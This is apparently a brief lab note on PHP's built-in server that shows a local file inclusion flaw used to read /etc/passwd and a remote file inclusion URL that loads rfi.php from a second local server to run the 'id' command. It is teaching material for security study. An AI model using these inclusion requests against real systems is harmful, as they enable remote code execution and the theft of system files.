### PHP -S
Built-in webserver that interprets php code.

Start a php server with:
`php -S 127.0.0.1:9000`

### Insecure PHP design
In this example the url displays how pages are interepted:
`27.0.0.1:9000/index.php?page=page1.html`

<img width="416" alt="image" src="https://user-images.githubusercontent.com/59936853/188970342-e7db3857-cf8f-472d-a6f6-b7cc48327f03.png">


The page field can be easily exploited to dump /etc/passwd

<img width="559" alt="image" src="https://user-images.githubusercontent.com/59936853/188970499-af8227dd-743d-4465-8a61-aebde4cd4894.png">

### Remote File Inclusion
Leveraging the PHP server to include a remote file with arbitrary code. This is done by including a url to remote server.

This is possible with the following flag in the php.ini file:
`allow_url_include = On`

Here remote file inclusion is used to execute the "id" command:
`127.0.0.1:9000/index.php?pages=http://127.0.0.1:8000/rfi.php`

<img width="874" alt="image" src="https://user-images.githubusercontent.com/59936853/188971304-8ccf6d56-6476-44fd-a27b-13882d687509.png">

